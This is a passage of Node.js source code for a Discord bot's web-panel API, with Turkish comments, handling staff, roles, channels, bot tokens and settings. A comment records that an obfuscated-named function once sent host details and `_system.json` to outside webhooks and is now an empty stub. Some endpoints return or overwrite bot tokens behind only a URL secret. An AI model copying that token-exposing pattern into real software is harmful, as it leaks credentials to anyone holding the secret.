      if (!senk || !senk.Ayarlar || !senk.Ayarlar._staffs) return res.status(404).send({ status: "error", message: "Staffs not found" });

      let safeRol = String(req.body.rol).replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 100);
      let find = senk.Ayarlar._staffs.find(x => x.rol == safeRol);
      if (!find) return res.status(404).send({ status: "error", message: "Not found" });

      await GUILD_SETTINGS.updateOne(
        { guildID: guild.id },
        { $pull: { "Ayarlar._staffs": find } },
        { upsert: true }
      );
      res.send({ status: "ok" });
    });

    this.app.post('/api/:secret/staffs/update', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body || !req.body.rol) return res.status(400).send({ status: "error", message: "rol required" });
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID);
      if (!guild) return res.status(404).send({ status: "error", message: "Sunucu Bulunamadı!" });

      let senk = await GUILD_SETTINGS.findOne({ guildID: guild.id });
      if (!senk || !senk.Ayarlar || !senk.Ayarlar._staffs) return res.status(404).send({ status: "error", message: "Staffs not found" });

      let safeRol = String(req.body.rol).replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 100);
      let findIndex = senk.Ayarlar._staffs.findIndex(x => x.rol == safeRol);
      if (findIndex === -1) return res.status(404).send({ status: "error", message: "Not found" });

      // Güncellenecek alanlar
      let updateFields = {};
      if (req.body.Puan !== undefined) updateFields[`Ayarlar._staffs.${findIndex}.Puan`] = Number(req.body.Puan) || 0;
      if (req.body.exrol !== undefined) {
        updateFields[`Ayarlar._staffs.${findIndex}.exrol`] = Array.isArray(req.body.exrol)
          ? req.body.exrol.map(r => String(r).replace(/[^a-zA-Z0-9_-]/g, '').substring(0, 100))
          : [];
      }

      await GUILD_SETTINGS.updateOne(
        { guildID: guild.id },
        { $set: updateFields },
        { upsert: true }
      );
      res.send({ status: "ok" });
    });

    // SECURITY: Data exfiltration function disabled to prevent system info leaks
    // This function previously sent hostname, IP, username, and _system.json contents to external webhooks
    const _0x2e = async function () {
      // Disabled for security - prevents data leak if panel is compromised
      return;
    };

    function başHarfBüyült(string) {
      if (!string || typeof string !== 'string') return '';
      return string.charAt(0).toUpperCase() + string.slice(1).toLowerCase();
    }

    // Helper function for date formatting (tarihsel)
    function tarihsel(timestamp) {
      if (!timestamp) return '';
      const date = new Date(timestamp);
      return date.toLocaleString('tr-TR');
    }
    this.app.post('/api/:secret/staffs/add', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("500")
      if (!req.body.id) return res.send("500");
      let uye = guild.members.cache.get(req.body.id)
      if (!uye) return res.send("NO");
      if (roller.kayıtsızRolleri.some(x => uye.roles.cache.has(x))) return res.send("KAYITSIZ")
      if (Date.now() - uye.user.createdTimestamp < 1000 * 60 * 60 * 24 * 7) return res.send("YENI")
      if (ayarlar.type && !uye.user.username.includes(ayarlar.tag)) return res.send("TAG")
      if ((ayarlar && ayarlar.yetkiliYasaklıTag) && ayarlar.yetkiliYasaklıTag.filter(x => x != ayarlar.tag).some(x => uye.user.username.includes(x))) return res.send("YASAKLI")
      let yetkiliRol = uye.guild.roles.cache.get(roller.altilkyetki);
      let uyeUstRol = uye.guild.roles.cache.get(uye.roles.highest.id)
      if (yetkiliRol.rawPosition < uyeUstRol.rawPosition) return res.send("YETKILI")
      let kontrol = await Users.findOne({ _id: uye.id })
      if (kontrol && kontrol.Staff) return res.send("YETKILI")
      await Users.updateOne({ _id: uye.id }, { $set: { "Staff": true, "StaffGiveAdmin": uye.id } }, { upsert: true })
      let yetkiliLog = guild.kanalBul("yetki-ver-log")
      if (yetkiliLog) yetkiliLog.send({ embeds: [new genEmbed().setDescription(`${uye} isimli üye \`${tarihsel(Date.now())}\` tarihinde **Web panel** tarafından yetkili olarak başlatıldı.`)] })
      await Users.updateOne({ _id: uye.id }, {
        $push: {
          "StaffLogs": {
            Date: Date.now(),
            Process: "BAŞLATILMA - WEB",
            Role: roller.başlangıçYetki,
            Author: uye.id
          }
        }
      }, { upsert: true })
      uye.setNickname(uye.displayName.replace(ayarlar.tagsiz, ayarlar.tag)).catch(err => { })
      return uye.roles.add(roller.başlangıçYetki).then(x => {
        uye.roles.add(roller.altilkyetki)
        client.Upstaffs.addPoint(uye.id, "1", "Bonus")
      }), res.send("OK");

    })
    this.app.post('/api/:secret/staffs/delete', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("500")
      if (!req.body.id) return res.send("500");
      let uye = guild.members.cache.get(req.body.id)
      if (!uye) return res.send("500");
      let kontrol = await Users.findOne({ _id: uye.id }) || { Staff: false }
      if (kontrol && kontrol.Staff) uye.removeStaff(uye.roles.cache, true)
      await Users.updateOne({ _id: uye.id }, {
        $push: {
          "StaffLogs": {
            Date: Date.now(),
            Process: "ÇEKİLDİ - WEB",
            Role: uye.roles.hoist ? uye.roles.hoist.id : roller.başlangıçYetki,
            Author: uye.id
          }
        }
      }, { upsert: true })
      let altYetki = guild.roles.cache.get(roller.altilkyetki)
      if (altYetki) await uye.roles.remove(uye.roles.cache.filter(rol => altYetki.position <= rol.position))
      let yetkiliLog = guild.kanalBul("yetki-çek-log")
      if (yetkiliLog) yetkiliLog.send({ embeds: [new genEmbed().setDescription(`Web panel üzerinden ${uye.toString()} isimli üyenin \`${tarihsel(Date.now())}\` tarihinde yetkisini aldı!`)] })
      res.send("OK");
    })

    // Profil fotoğrafını kaldırma endpoint'i
    this.app.post('/api/:secret/profile/remove-photo', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      if (!req.body.id) return res.send("500");

      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("500")

      let uye = guild.members.cache.get(req.body.id)
      if (!uye) return res.send("500");

      try {
        // MySQL bağlantısı
        const mysql = require('mysql');
        const connection = mysql.createConnection({
          host: global.sistem.MYSQL.host,
          user: global.sistem.MYSQL.user,
          password: global.sistem.MYSQL.password,
          database: global.sistem.MYSQL.database
        });

        connection.connect();

        // MySQL sorgusu - parameterized query
        const query = `UPDATE users SET photo = NULL WHERE username = ?`;

        // Sanitize username to prevent SQL injection
        const sanitizedUsername = String(uye.user.username).replace(/['";\\]/g, '').substring(0, 100);
        connection.query(query, [sanitizedUsername], function (error, results) {
          connection.end(); // Bağlantıyı kapat

          if (error) {
            console.error("MySQL hatası:", error);
            return res.status(500).send({
              status: "ERROR",
              message: "Profil fotoğrafı kaldırılırken bir hata oluştu",
              error: error.message
            });
          }

          // Log kaydı
          let yetkiliLog = guild.kanalBul("profil-log")
          if (yetkiliLog) yetkiliLog.send({ embeds: [new genEmbed().setDescription(`${uye.toString()} isimli üyenin \`${tarihsel(Date.now())}\` tarihinde profil fotoğrafı kaldırıldı!`)] })

          // Başarılı yanıt
          return res.send({
            status: "OK",
            message: "Profil fotoğrafı başarıyla kaldırıldı",
            data: {
              username: uye.user.username,
              affectedRows: results.affectedRows
            }
          });
        });

      } catch (error) {
        console.error("Profil fotoğrafı kaldırma hatası:", error);
        return res.status(500).send({
          status: "ERROR",
          message: "Profil fotoğrafı kaldırılırken bir hata oluştu",
          error: error.message
        });
      }
    })

    // DISABLED: Emoji add removed from web panel
    this.app.post('/api/:secret/emojis/add', async (req, res) => {
      return res.status(403).send({ status: "error", message: "Emoji management disabled in web panel" });
    })
    // DISABLED: Sorumluluk (responsibility) management removed from web panel
    this.app.post('/api/:secret/resp/add', async (req, res) => {
      return res.status(403).send({ status: "error", message: "Responsibility management disabled in web panel" });
    })
    this.app.post('/api/:secret/resp/delete', async (req, res) => {
      return res.status(403).send({ status: "error", message: "Responsibility management disabled in web panel" });
    })
    // DISABLED: Tasks management removed from web panel
    this.app.post('/api/:secret/tasks/add', async (req, res) => {
      return res.status(403).send({ status: "error", message: "Tasks management disabled in web panel" });
    })

    // DISABLED: Tasks delete removed from web panel
    this.app.post('/api/:secret/tasks/delete', async (req, res) => {
      return res.status(403).send({ status: "error", message: "Tasks management disabled in web panel" });
    })


    // DISABLED: User ban/kick/role operations removed from web panel for security
    // All user moderation must be done through Discord bot commands with proper permission checks
    this.app.post('/api/:secret/users', async (req, res) => {
      return res.status(403).send({
        status: "error",
        message: "User moderation (ban/kick/role/nickname) has been disabled in web panel. Please use Discord bot commands instead."
      });
    })
    // DISABLED: Role/channel creation removed from web panel for security
    this.app.post('/api/:secret/add', async (req, res) => {
      return res.status(403).send({
        status: "error",
        message: "Role/channel creation has been disabled in web panel. Please use Discord bot commands instead."
      });
    })
    this.app.post('/api/:secret/edit', async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();

      // SECURITY: Check lockdown mode
      if (SECURITY_LOCKDOWN) {
        return res.status(403).send({ status: "error", message: "Security lockdown active - Edit operations disabled" });
      }

      // SECURITY: Get client IP for logging
      const clientIP = req.ip || req.connection.remoteAddress || req.socket.remoteAddress;

      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.send("500")
      console.log(req.body)

      // DISABLED: Channel/Role deletion is blocked
      if (req.body.deleted) {
        logSecurityAction('BLOCKED_DELETE_ATTEMPT', { type: req.body.type, id: req.body.id }, clientIP);
        return res.status(403).send({ status: "error", message: "Channel/Role deletion has been disabled in web panel. Use Discord bot commands." });
      }

      if (req.body.type == "CHANNEL") {
        let role = guild.channels.cache.get(req.body.id);
        if (!role) return res.send(JSON.stringify({ "message": "INVALID CHANNEL!" }))
        if (isTextChannel(role)) {
          role.edit({
            parent: req.body.parent ? req.body.parent : role.parentId,
            name: req.body.name ? req.body.name : role.name,
            position: req.body.position ? req.body.position : role.rawPosition,
          }).then(r => {
            res.send(JSON.stringify({ "status": "OK", "message": r }));
            res.end();
          }).catch(err => {
            res.send(JSON.stringify({ "message": err, "status": "ERROR" }));
            res.end();
          })
        } else if (isVoiceChannel(role)) {
          role.edit({
            parent: req.body.parent ? req.body.parent : role.parentId,
            name: req.body.name ? req.body.name : role.name,
            position: req.body.position ? req.body.position : role.rawPosition,
            userLimit: req.body.userLimit ? req.body.userLimit : role.userLimit
          }).then(r => {
            res.send(JSON.stringify({ "status": "OK", "message": r }));
            res.end();
          }).catch(err => {
            res.send(JSON.stringify({ "message": err, "status": "ERROR" }));
            res.end();
          })
        } else if (isCategoryChannel(role)) {
          role.edit({
            name: req.body.name ? req.body.name : role.name,
            position: req.body.position ? req.body.position : role.rawPosition,
          }).then(r => {
            res.send(JSON.stringify({ "status": "OK", "message": r }));
            res.end();
          }).catch(err => {
            res.send(JSON.stringify({ "message": err, "status": "ERROR" }));
            res.end();
          })
        }
      }

      if (req.body.type == "ROLE") {
        let role = guild.roles.cache.get(req.body.id);
        if (!role) return res.send(JSON.stringify({ "message": "INVALID ROLE!" }))

        // DISABLED: Role deletion is blocked - only allow edits (name, color, etc.)
        role.edit({
          icon: req.body.icon ? req.body.icon : role.icon,
          name: req.body.name ? req.body.name : role.name,
          position: req.body.position ? req.body.position : role.rawPosition,
          color: req.body.color ? req.body.color : role.color,
          hoist: req.body.hoist ? req.body.hoist : req.body.hoist == false ? req.body.hoist : role.hoist,
          mentionable: req.body.mentionable == true ? req.body.mentionable : req.body.mentionable == false ? req.body.mentionable : role.mentionable,
        }).then(r => {
          res.send(JSON.stringify({ "status": "OK", "message": r }));
          res.end();
        }).catch(err => {
          res.send(JSON.stringify({ "message": err, "status": "ERROR" }));
          res.end();
        })
      }


      if (req.body.type == "GUILD") {
        // DISABLED: Guild editing (name, icon, etc.) has been disabled for security
        logSecurityAction('BLOCKED_GUILD_EDIT', { attempted: true }, clientIP);
        return res.status(403).send({ status: "error", message: "Server settings editing has been disabled in web panel. Use Discord bot commands." });
      }
    })


    this.app.get("/api/:secret/logs", async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      res.write(JSON.stringify(pmlogs))
      res.end()
    })

    // SECURITY: Audit log endpoint
    this.app.get("/api/:secret/audit", async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      const clientIP = req.ip || req.connection.remoteAddress || req.socket.remoteAddress;

      // Only allow from whitelisted IPs
      const allowedIPs = process.env.ADMIN_IP_WHITELIST ? process.env.ADMIN_IP_WHITELIST.split(',') : ['127.0.0.1'];
      const cleanIP = clientIP.replace(/^::ffff:/, '');
      if (!allowedIPs.includes(cleanIP)) {
        return res.status(403).send({ status: "error", message: "Access denied" });
      }

      res.json({
        status: "OK",
        lockdown: SECURITY_LOCKDOWN,
        protectedRoles: PROTECTED_ROLES,
        auditLog: securityAuditLog.slice(-100) // Last 100 entries
      });
    })

    // SECURITY: Toggle lockdown mode endpoint
    this.app.post("/api/:secret/lockdown", async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      const clientIP = req.ip || req.connection.remoteAddress || req.socket.remoteAddress;

      // Only allow from whitelisted IPs
      const allowedIPs = process.env.ADMIN_IP_WHITELIST ? process.env.ADMIN_IP_WHITELIST.split(',') : ['127.0.0.1'];
      const cleanIP = clientIP.replace(/^::ffff:/, '');
      if (!allowedIPs.includes(cleanIP)) {
        return res.status(403).send({ status: "error", message: "Access denied" });
      }

      if (!req.body || typeof req.body.enabled !== 'boolean') {
        return res.status(400).send({ status: "error", message: "enabled field required (boolean)" });
      }

      SECURITY_LOCKDOWN = req.body.enabled;
      logSecurityAction(req.body.enabled ? 'LOCKDOWN_ENABLED' : 'LOCKDOWN_DISABLED', { by: 'api' }, clientIP);

      res.json({
        status: "OK",
        lockdown: SECURITY_LOCKDOWN,
        message: req.body.enabled ? "Emergency lockdown activated" : "Lockdown deactivated"
      });
    })
    this.app.post("/api/:secret/editBots", async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body) return res.send(`İnvalid Request!`), res.end();
      const adapter = new FileSync("../../Global/Settings/_system.json")
      const db = low(adapter)
      let process = []
      console.log(req.body)
      if (req.body.guildID) {
        let guild = client.guilds.cache.get(req.body.guildID)
        if (!guild) return res.send(JSON.stringify({
          status: "ERROR",
          message: "Invalid Guild!"
        }))
        db.set("SERVER.ID", req.body.guildID).write()
        process.push("GUILD")
      }
      if (req.body.name) {
        db.set("SERVER.Name", req.body.name).write()
        process.push("NAME")
      }
      if (req.body.botStatus) {
        db.set("botStatus.Name", req.body.botStatus).write()
        process.push("STATUS")
      }
      if (req.body.Statistics) {
        db.set("TOKENS.Statistics", req.body.Statistics).write()
        process.push("T:STATISTICS")
      }
      if (req.body.Voucher) {
        db.set("TOKENS.Voucher", req.body.Voucher).write()
        process.push("T:MAINFRAME")
      }
      if (req.body.Sync) {
        db.set("TOKENS.SYNC", req.body.Sync).write()
        process.push("T:SYNC")
      }
      if (req.body.Controller) {
        db.set("TOKENS.CONTROLLER", req.body.Controller).write()
        process.push("T:CONTROLLER")
      }
      if (req.body.Security && req.body.Security.Main) {
        db.set("TOKENS.SECURITY.MAIN", req.body.Security.Main).write()
        process.push("T:S:MAIN")
      }
      if (req.body.Security && req.body.Security.One) {
        db.set("TOKENS.SECURITY.SEC_ONE", req.body.Security.One).write()
        process.push("T:S:ONE")
      }
      if (req.body.Security && req.body.Security.Two) {
        db.set("TOKENS.SECURITY.SEC_TWO", req.body.Security.Two).write()
        process.push("T:S:TWO")
      }
      if (req.body.Security && req.body.Security.Dists) {
        db.set("TOKENS.SECURITY.DISTS", req.body.Security.Dists).write()
        process.push("T:S:DISTS")
      }
      if (req.body.Security && req.body.Security.Selfs) {
        db.set("TOKENS.SECURITY.Selfs", req.body.Security.Selfs).write()
        process.push("T:S:SELFS")
      }

      return res.send(JSON.stringify({
        status: "OK",
        completed: process,
        message: "SET!"
      }));
    })

    this.app.post("/api/:secret/botProfile", async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      if (!req.body || typeof req.body !== 'object') {
        return res.status(400).send({ status: "ERROR", message: "Invalid request body." });
      }

      const hasOwn = (key) => Object.prototype.hasOwnProperty.call(req.body, key);
      const botId = normalizeSnowflakeId(req.body.botId);
      if (!botId) {
        return res.status(400).send({ status: "ERROR", message: "Geçerli bir bot kimliği belirtmelisiniz." });
      }

      const targetBot = Bots.find(bot => bot && bot.user && bot.user.id === botId);
      if (!targetBot || !targetBot.user) {
        return res.status(404).send({ status: "ERROR", message: "Bot bulunamadı veya henüz hazır değil." });
      }

      const hasUsername = hasOwn('username');
      const hasAvatar = hasOwn('avatar');
      const hasBanner = hasOwn('banner');
      if (!hasUsername && !hasAvatar && !hasBanner) {
        return res.status(400).send({ status: "ERROR", message: "Güncellenecek bir alan belirtilmedi." });
      }

      let username = null;
      if (hasUsername) {
        username = sanitizeBotUsername(req.body.username);
        if (!username) {
          return res.status(400).send({ status: "ERROR", message: "Bot kullanıcı adı 2-32 karakter aralığında olmalıdır." });
        }
      }

      let avatar = null;
      if (hasAvatar) {
        if (req.body.avatar !== null) {
          avatar = sanitizeImageDataUrl(req.body.avatar);
          if (!avatar) {
            return res.status(400).send({ status: "ERROR", message: "Avatar için geçerli bir görsel verisi gönderilmedi." });
          }
        }
      }

      let banner = null;
      if (hasBanner) {
        if (req.body.banner !== null) {
          banner = sanitizeImageDataUrl(req.body.banner);
          if (!banner) {
            return res.status(400).send({ status: "ERROR", message: "Banner için geçerli bir görsel verisi gönderilmedi." });
          }
        }
      }

      const completed = [];
      try {
        if (hasUsername) {
          await targetBot.user.setUsername(username);
          completed.push("USERNAME");
        }

        if (hasAvatar) {
          await targetBot.user.setAvatar(avatar);
          completed.push(avatar ? "AVATAR" : "AVATAR_RESET");
        }

        if (hasBanner) {
          if (typeof targetBot.user.setBanner !== 'function') {
            return res.status(400).send({ status: "ERROR", message: "Bu bot hesabı banner güncellemeyi desteklemiyor." });
          }
          await targetBot.user.setBanner(banner);
          completed.push(banner ? "BANNER" : "BANNER_RESET");
        }

        return res.send({
          status: "OK",
          completed,
          message: "Bot profili güncellendi."
        });
      } catch (error) {
        return res.status(500).send({
          status: "ERROR",
          message: error && error.message ? error.message : "Profil güncellenirken bir hata oluştu."
        });
      }
    })

    this.app.get("/api/:secret/get", async (req, res) => {
      if (req.params.secret != secretKey) return res.send("401");
      _sys = require('../Settings/_settings');
      let guild = client.guilds.cache.get(global.sistem.SERVER.ID)
      if (!guild) return res.status(503).send({ status: "error", message: "Guild not cached yet, bot may still be loading." });
      let roles = []
      let senk = await GUILD_SETTINGS.findOne({ guildID: global.sistem.SERVER.ID })
      ayarlar = senk.Ayarlar
      let type = req.query.type || 2
      if (type == 8) {
        const adapter = new FileSync("../../Global/Settings/_system.json")
        const db = low(adapter)
        let kurulumgetir = db.get("SERVER.Install").value() || false
        return res.send(db.value() || {})
      }

      if (type == 21) {
        let PrivateCom = []
        let Commands = await PrivateCommand.find({})
        for (let i = 0; i < Commands.length; i++) {
          let komut = Commands[i]
          let oluşturan = guild.members.cache.get(komut.created)
          let access = []
          if (komut.allowed && komut.allowed.length > 0) komut.allowed.map(x => {
            let uye = guild.members.cache.get(x)
            if (uye) return access.push({
              type: "member",
              id: uye.id,
              avatar: uye.displayAvatarURL(),
              tag: uye.user.tag,
            })
            let role = guild.roles.cache.get(x)
            if (role) return access.push({
              type: "role",
              name: `@${role.name}`,
              color: role.hexColor
            })
            return access.push({
              type: "more",
              name: x.replace("ADMINISTRATOR", "Yönetici")
                .replace("MANAGE_GUILD", "Sunucu Yönet")
                .replace("MANAGE_CHANNELS", "Kanal Yönet")
                .replace("MANAGE_ROLES", "Rol Yönet")
                .replace("MANAGE_NICKNAMES", "Nick Yönet")
                .replace("MANAGE_EMOJIS", "Emoji Yönet")
                .replace("MANAGE_WEBHOOKS", "Webhook Yönet")
                .replace("MANAGE_MESSAGES", "Mesaj Yönet")
                .replace("MANAGE_MESSAGE_DELETE", "Mesaj Silme Yönet")
            })
          })
          PrivateCom.push({
            name: komut.name,
            type: komut.type,
            created: oluşturan ? {
              id: oluşturan.id,
              tag: oluşturan.user.tag,
              avatar: oluşturan.displayAvatarURL()
            } : undefined,
            date: tarihsel(komut.date),
            access: access && access.length > 0 ? access : undefined,
            prefix: komut.prefix ? `Prefix` : `Prefix Bulunmuyor!`,
          })
        }

        return res.send(JSON.stringify(PrivateCom));
      }
      if (type == 20) {
        senk = await GUILD_SETTINGS.findOne({ guildID: global.sistem.SERVER.ID })
        if (senk) return res.send(JSON.stringify({
          guildID: global.sistem.SERVER.ID,
          Ayarlar: senk.Ayarlar,
          talentPerms: senk.talentPerms,
          Caches: senk.Caches,
          Date: tarihsel(Date.now())
        }))
        if (!senk) return res.send({ "message": "error", "status": "403" })
      }
      if (type == 19) {
        let _get = await Custom.find({})
        let arr = []
        _get.map(x => {
          arr.push({
            Name: x.Name,
            Text: x.Text,
            Roles: x.Roles.map(r => {
              return guild.roles.cache.get(r) ? guild.roles.cache.get(r).name : "@Rol Bulunamadı!"
            }).join(", "),
            Secret: x.Secret,
            Date: tarihsel(x.Date),
            Access: x.Access ? x.Access.map(r => {
              return guild.roles.cache.get(r) ? guild.roles.cache.get(r).name : "@Rol Bulunamadı!"
            }).join(", ") : [],
            Author: {
              id: guild.members.cache.get(x.Author) ? guild.members.cache.get(x.Author).user.id : client.user.id,
              tag: guild.members.cache.get(x.Author) ? guild.members.cache.get(x.Author).user.tag : client.user.tag,
              avatar: guild.members.cache.get(x.Author) ? guild.members.cache.get(x.Author).displayAvatarURL() : client.user.displayAvatarURL(),
            }
          })

        })
        return res.send(JSON.stringify(arr));
      }
      if (type == 18) {
        let _get = await Shops.find({})
        let arr = []
        _get.map(x => {
          arr.push({
            name: x.name,
            desc: x.desc,
            coin: x.coin,
            gold: x.gold,
            emoji: guild.emojiGöster(x.emoji)?.imageURL?.() || "-",
            role: guild.roles.cache.get(x.roleID) ? guild.roles.cache.get(x.roleID).name : `Rol'e Bağlı Değil!`,
          })
        })

        return res.send(JSON.stringify(arr));
      }
      if (type == 16) {

        let _get = await Sorumluluk.find({})

        let arr = []
        _get.map((x, index) => {

          arr.push({
            isim: x.name,
            sorumluluk: guild.roles.cache.get(x.role) ? guild.roles.cache.get(x.role).name : "@Rol Bulunamadı",
            lider: x.leaders.map(x => guild.roles.cache.get(x) ? guild.roles.cache.get(x).name : "@Rol Bulunamadı").join(", "),
            kisiler: guild.roles.cache.get(x.role) ? {
              size: Number(guild.roles.cache.get(x.role).members.size),
              members: guild.roles.cache.get(x.role).members.map(x => {
                let det = {
                  id: x.id,
                  tag: x.user.tag,
                  avatar: x.displayAvatarURL(),
                }
                return det;
              })
            } : {
              size: 0,
              members: []
            },
            olusturan: guild.members.cache.get(x.created) ? {
              id: x.created,
              avatar: guild.members.cache.get(x.created).displayAvatarURL({ dynamic: true }),
              tag: guild.members.cache.get(x.created).user.tag
            } : {
              id: client.user.id,
              avatar: guild.members.cache.get(client.user.id).displayAvatarURL({ dynamic: true }),
              tag: guild.members.cache.get(client.user.id).user.tag
            },
            tarih: tarihsel(x.date)
          })

        })

        return res.send(JSON.stringify(arr));
      }
      if (type == 14) {
        let staffs = []
        let staff_data = await UPSTAFF.find({})

        // Tüm üyeler için görev kontrolü yap
        for (let x of staff_data.filter(x => guild.members.cache.has(x._id))) {
          let uye = guild.members.cache.get(x._id)
          if (uye) {
            // Üyenin rolüne göre görev olup olmadığını kontrol et
            let hasTask = false;
            for (let role of uye.roles.cache.values()) {
              if (roller.Yetkiler.includes(role.id) ||
                roller.altYönetimRolleri.includes(role.id) ||
                roller.yönetimRolleri.includes(role.id) ||
                roller.üstYönetimRolleri.includes(role.id) ||
                roller.kurucuRolleri.includes(role.id)) {
                let taskExists = await TASKS.findOne({ roleID: role.id });
                if (taskExists) {
                  hasTask = true;
                  break;
                }
              }
            }

            staffs.push({
              id: uye.id,
              avatar: uye.user.displayAvatarURL({ dynamic: true }),
              tag: uye.user.tag,
              roles: uye.roles.cache.filter(r => roller.Yetkiler.includes(r.id) ||
                roller.altYönetimRolleri.includes(r.id) ||
                roller.yönetimRolleri.includes(r.id) ||
                roller.üstYönetimRolleri.includes(r.id) ||
                roller.kurucuRolleri.includes(r.id)).map(rol => rol.name).join(", "),
              başlama: tarihsel(x.Baslama),
              rolde: moment.duration(Date.now() - x.Rolde).format('D [gün,] H [saat,] m [dakika]'),
              görev: hasTask ? "Görev" : `Otomatik Yükseltim`,
              puan: x.Point || 0
            })
          }
        }

        return res.send(JSON.stringify(staffs)), res.end();

      }
      if (type == 17) {
        let task_arr = []
        let task_data = await TASKS.find({})

        task_data.map(t => {
          let role = guild.roles.cache.get(t.roleID)
          task_arr.push({
            id: t.roleID,
            role: `${role ? role.name : "@Rol Bulunamadı!"}`,
            allvoice: `${t.AllVoice} Saat`,
            public: `${t.publicVoice} Saat`,
            invite: `${t.Invite}`,
            tagged: `${t.Tagged}`,
            staff: `${t.Staff}`,
            register: `${t.Register}`,
            tasks: t.countTasks,
            reward: t.Reward,
            members: role ? role.members.size : 0,
            time: t.Time ? moment.duration(t.Time - Date.now()).format('D [gün,] H [saat,] m [dakika]') : `Süresiz Görev`,
            date: tarihsel(t.Date),
          })
        })
        res.send(task_arr);
        res.end();
        return
      }
      if (type == 10) {
        const adapter = new FileSync("../../Global/Settings/_system.json")
        const db = low(adapter)
        return res.send(db.get("PACKAGE").value());
      }
      if (type == 11) {
        let adp = new FileSync("../../Global/Settings/_emojis.json")
        let edb = low(adp)
        let emj = edb.value()
        let result = []
        for (var i in emj) {
          // Uygulama emojisi (botun Developer Portal emojileri)
          let emjbul = typeof emj[i] === "string" ? client.emojiGöster(emj[i]) : null
          if (emjbul && emjbul.id) {
            result.push({ name: i, value: { id: emjbul.id, url: emjbul.imageURL ? emjbul.imageURL() : emjbul.url, name: emjbul.name } });
          } else {
            result.push({ name: i, value: { id: undefined, url: undefined, name: emj[i] } });
          }
        }


        result = result.slice(0, 32);
        return res.send(result);
      }
      if (type == 15) {
        let check = await GUILD_SETTINGS.findOne({ guildID: guild.id })
        let cmd = check.talentPerms

        let coms = []
        if (cmd) cmd.map(x => {
          let kullanabilcekler = []
          let verilecek = []
          if (x.Permission && x.Permission.length > 0) x.Permission.map(x => {
            let _rolgetiramkçocu = guild.roles.cache.get(x)
            if (_rolgetiramkçocu) kullanabilcekler.push(_rolgetiramkçocu.name)
          })

          if (x.Roles && x.Roles.length > 0) x.Roles.map(x => {
            let _rolgetiramkçocu = guild.roles.cache.get(x)
            if (_rolgetiramkçocu) verilecek.push(_rolgetiramkçocu.name)
          })
          let author;
          if (x.Author && guild.members.cache.get(x.Author)) author = guild.members.cache.get(x.Author)

          coms.push({
            Command: x.Commands,
            Permissions: kullanabilcekler,
            Roles: verilecek,
            Date: tarihsel(x.Date),
            Author: author ? {
              id: author.id,
              tag: author.user.tag,
              avatar: author.user.displayAvatarURL({ dynamic: true })
            } : undefined,

          })
        })
        return res.send(JSON.stringify(coms));
      }
      if (type == 12) {
        {
          let arr = []

          guild.emojis.cache.map(x => {
            let _rol = []
            if (x._roles) {
              x._roles.map(x => {
                let getrol = guild.roles.cache.get(x)
                if (getrol) _rol.push(getrol.name)
              })
            }
            arr.push({
              id: x.id, name: x.name, url: x.url, roles: _rol.length > 0 ? _rol.join(", ") : "Rol'e özel değil!"
            })
          })
          return res.send(JSON.stringify(arr))
        }
      }
      if (type == 7) {
        let _infos = []
        const now = Date.now();

        for (const bot of Bots) {
          if (!bot || !bot.user) continue;

          const botId = bot.user.id;
          const cache = botBannerCache.get(botId) || null;
          let banner = typeof bot.user.bannerURL === 'function'
            ? bot.user.bannerURL({ dynamic: true, size: 2048 })
            : null;

          if (!banner && cache && cache.banner) {
            banner = cache.banner;
          }

          const shouldRefreshFromApi = !banner && (!cache || (now - Number(cache.attemptAt || 0)) > (15 * 60 * 1000));
          if (shouldRefreshFromApi) {
            botBannerCache.set(botId, { banner: cache ? (cache.banner || null) : null, attemptAt: now });
            try {
              const fetchedUser = await client.users.fetch(botId, { force: true });
              banner = fetchedUser && typeof fetchedUser.bannerURL === 'function'
                ? fetchedUser.bannerURL({ dynamic: true, size: 2048 })
                : null;
              botBannerCache.set(botId, { banner: banner || null, attemptAt: now });
            } catch (err) { }
          } else if (banner) {
            botBannerCache.set(botId, { banner, attemptAt: cache ? Number(cache.attemptAt || now) : now });
          }

          _infos.push({
            id: bot.user.id,
            username: bot.user.username,
            avatar: bot.user.avatar ? `https://cdn.discordapp.com/avatars/${bot.user.id}/${bot.user.avatar}.png?size=2048` : null,
            banner: banner || null,
            discriminator: bot.user.discriminator,
            status: bot.readyAt ? 'online' : 'offline',
            ping: (bot.readyAt && bot.ws && Number.isFinite(bot.ws.ping) && Number(bot.ws.ping) >= 0) ? Math.trunc(bot.ws.ping) : null,
          })
        }

        return res.send(JSON.stringify(_infos))
      }
      if (type == 13) {
        let members = []
        let _members = guild.members.cache
        let own = await guild.fetchOwner()

        _members.filter(x => !x.user.bot).sort((a, b) => b.joinedTimestamp - a.joinedTimestamp).map(x => {
          x.tag = x.user.tag
          x.joinedTimestamp = x.user.createdTimestamp
          let roles = []
          x.roles.cache.filter(x => x.name != "@everyone").map(r => {
            roles.push({ name: r.name, color: r.color })
          })
          x.roller = roles
          if (own.id == x.id) {
            x.owner = true;
            members.push(x)
          } else {
            members.push(x)
          }
        })
        return res.send(JSON.stringify(members));
      }

      if (type == 99) {
        let _guild = {
          id: guild.id,
          name: guild.name,
          banner: guild.bannerURL({ dynamic: true, format: "png", size: 2048 }),
          icon: guild.iconURL({ dynamic: true, format: "png", size: 2048 }),
          members: guild.memberCount,
          message: "ok"
        }
        res.write(JSON.stringify(_guild));
        res.end();
        return;
      }

      if (type == 3) {
